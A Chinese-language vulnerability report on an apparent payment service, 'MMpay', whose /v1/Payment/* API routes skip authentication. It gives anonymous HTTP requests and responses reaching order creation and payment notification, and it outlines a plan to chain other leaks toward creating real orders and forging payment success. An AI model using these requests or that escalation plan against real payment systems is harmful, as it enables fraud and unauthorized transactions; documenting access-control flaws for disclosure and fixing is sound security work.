# MMpay /v1/Payment/* 鉴权中间件漏配（未授权下单入口）

## 结论
- 同类 s 管理台接口（ChannelAdmin / App / CashPayout / AdminUser …）全部返回 `{"code":20009,"msg":"未登录或登录超时"}`；
- 同一 host 下 `/v1/Payment/*` 任意 action 不返回 20009，直接进入业务逻辑（参数校验 → 渠道选择 → 订单查找）；
- 判定：**针对性路由中间件漏配**，不是全局无鉴权。

## 前置条件
- 网络可达 `<API_HOST>`（MMpay 前端根 `/config.json` 的 `api` 字段）；
- 无需 Cookie / Authorization / sessionid；
- 请求体为 JSON，无需 X-Device-Id（该头只影响 `/v1/login/*`）。

## 复现请求与回显

### 1) 阴性对照（证明中间件存在）
```http
GET /v1/ChannelAdmin/getList HTTP/1.1
Host: <API_HOST>
```
```json
{"code":20009,"msg":"未登录或登录超时","data":null}
```
同条件 `/v1/App/getInfo`、`/v1/CashPayout/getListCashPayout` 一致。

### 2) 判据 A：匿名请求进入参数校验层
```http
POST /v1/Payment/CreateOrder HTTP/1.1
Host: <API_HOST>
Content-Type: application/json

{}
```
```json
HTTP/1.1 200
{"code":51,"msg":"用户ID不能为空","data":null}
```

### 3) 判据 B：穿过 uid/金额校验，进入渠道选择
```http
POST /v1/Payment/CreateOrder HTTP/1.1
Host: <API_HOST>
Content-Type: application/json

{"uid":1,"currency":"USD","amount":"0.01","payment_method":"cash","channelId":"1","customerName":"probe","remark":"probe"}
```
```json
HTTP/1.1 200
{"code":300021,"msg":"没有可用渠道, 请联系管理员设置渠道","data":null}
```
说明：uid 与 amount 校验已通过，随后在「按 uid/channelId 选渠道」处因该 uid 无绑定渠道而终止 —— 业务逻辑链路可达。

### 4) 判据 C：订单通知触发接口
```http
POST /v1/Payment/triggerNotification HTTP/1.1
Host: <API_HOST>
Content-Type: application/json

{"orderId":"probe123"}
```
```json
HTTP/1.1 200
{"code":300025,"msg":"订单不存在","data":null}
```
进入订单查找逻辑；若提供真实 orderId 则会驱动订单状态变更（本次未取得有效 orderId，未验证）。

```http
GET /v1/Payment/triggerNotificationList HTTP/1.1
Host: <API_HOST>
```
```json
HTTP/1.1 200
{"code":0,"msg":"","data":null}
```

## 业务码含义（本实例实测）
| code | 含义 |
|---|---|
| 20009 | 未登录或登录超时（鉴权中间件拦截） |
| 51 | 用户ID不能为空（参数校验） |
| 300021 | 没有可用渠道, 请联系管理员设置渠道 |
| 300025 | 订单不存在 |
| 0 | 成功（triggerNotificationList 匿名返回） |

## 影响边界（如实）
- 已证明：匿名者可以触达下单与支付通知业务逻辑，具备"匿名建单 / 匿名伪造支付成功"的**入口**；
- 未证明：未构造出成功订单、未造成实际资金变动。卡点：① 平台侧未知可用的代付/出金渠道（300021）；② 无有效 orderId 可供 triggerNotification 驱动；③ uid 需为有绑定渠道的真实用户。
- 后续推进方向：从 `/v1/ConfigData/getData`（未授权可读配置）、`/v1/Open/*`（前端硬编码密钥）等同类发现中补齐 uid/渠道/orderId，再回到本接口构造一笔真实订单并跟踪落地状态。

## 失败与误判
- 回 20009 → 已修补或前缀不同；
- 回 404/502 → 打的是前端域或被代理截断，先取 `/config.json` 的 api 域名并 `--noproxy '*'`；
- 300021 不可当作成功，只能判"业务逻辑可达"；
- 必须做阴性对照，否则无法区分"路由漏配"与"整站无鉴权"。
